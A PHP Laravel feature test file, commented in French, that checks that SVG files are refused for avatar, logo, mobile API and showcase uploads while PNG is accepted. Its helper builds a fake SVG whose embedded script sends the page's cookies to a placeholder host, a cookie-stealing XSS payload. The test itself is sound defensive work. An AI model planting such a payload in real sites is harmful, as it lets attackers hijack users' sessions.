<?php

namespace Tests\Feature;

use App\Modules\Admin\Modeles\Entreprise;
use App\Modules\Authentification\Modeles\Utilisateur;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Storage;
use Tests\TestCase;

/**
 * Aucun SVG n'est accepté en téléversement (17/12/2026).
 *
 * Un SVG est un document, pas une image : il porte du script, qui s'exécute
 * dès qu'on ouvre le fichier à son adresse — sur le domaine de Selflow, avec la
 * session de qui l'ouvre. Avatar, logos, vitrine : PNG, JPEG, WebP seulement.
 */
class TeleversementSansSvgTest extends TestCase
{
    use RefreshDatabase;

    private Entreprise $entreprise;
    private Utilisateur $admin;

    protected function setUp(): void
    {
        parent::setUp();
        Storage::fake('public');

        $this->entreprise = Entreprise::create([
            'nom' => 'Quincaillerie du plateau', 'modules_actifs' => ['principal', 'ventes', 'points_de_vente'],
        ]);
        $this->admin = Utilisateur::create([
            'nom' => 'Admin', 'prenom' => 'A', 'email' => 'admin@exemple.ci',
            'password' => Hash::make('secret-de-test'), 'role' => 'admin', 'statut' => 'actif',
            'entreprise_id' => $this->entreprise->id,
        ]);
    }

    private function svg(string $nom = 'logo.svg'): UploadedFile
    {
        return UploadedFile::fake()->createWithContent($nom,
            '<svg xmlns="http://www.w3.org/2000/svg"><script>document.location="https://exemple.invalid/"+document.cookie</script></svg>');
    }

    public function test_l_avatar_refuse_le_svg_et_accepte_le_png(): void
    {
        $this->actingAs($this->admin)->post(route('admin.mon_profil.enregistrer'), [
            'nom' => 'Admin', 'prenom' => 'A', 'avatar' => $this->svg('avatar.svg'),
        ])->assertSessionHasErrors('avatar');
        $this->assertNull($this->admin->fresh()->avatar_path);

        $this->actingAs($this->admin)->post(route('admin.mon_profil.enregistrer'), [
            'nom' => 'Admin', 'prenom' => 'A', 'avatar' => UploadedFile::fake()->image('avatar.png', 64, 64),
        ])->assertSessionHasNoErrors();
        $this->assertNotNull($this->admin->fresh()->avatar_path);
    }

    public function test_le_logo_de_l_entreprise_refuse_le_svg(): void
    {
        $this->actingAs($this->admin)->put(route('admin.entreprise.parametres.enregistrer'), [
            'nom' => 'Quincaillerie du plateau', 'logo' => $this->svg(),
        ])->assertSessionHasErrors('logo');
        $this->assertNull($this->entreprise->fresh()->logo_path);
    }

    public function test_l_api_mobile_refuse_le_svg(): void
    {
        $this->admin->forceFill(['jeton_api' => hash('sha256', 'jeton-admin')])->save();
        $entetes = ['Authorization' => 'Bearer jeton-admin', 'Accept' => 'application/json'];

        $this->post('/api/admin/entreprise/parametres', ['nom' => 'Quincaillerie du plateau', 'logo' => $this->svg()], $entetes)
            ->assertStatus(422)->assertJsonValidationErrors('logo');
        $this->post('/api/admin/entreprise/parametres', ['nom' => 'Quincaillerie du plateau', 'logo_fne' => $this->svg()], $entetes)
            ->assertStatus(422)->assertJsonValidationErrors('logo_fne');

        $this->assertNull($this->entreprise->fresh()->logo_path);
    }

    public function test_la_vitrine_refuse_le_svg(): void
    {
        $superadmin = Utilisateur::create([
            'nom' => 'Plateforme', 'prenom' => 'S', 'email' => 'super@selflow.ci',
            'password' => Hash::make('secret-de-test'), 'role' => 'superadmin', 'statut' => 'actif',
            'habilitations' => ['tableau_de_bord_superadmin', 'gestion_vitrine'],
        ]);

        $this->actingAs($superadmin)->post(route('superadmin.vitrine.sections.creer'), [
            'media' => $this->svg('illustration.svg'),
        ])->assertSessionHasErrors('media');
    }
}
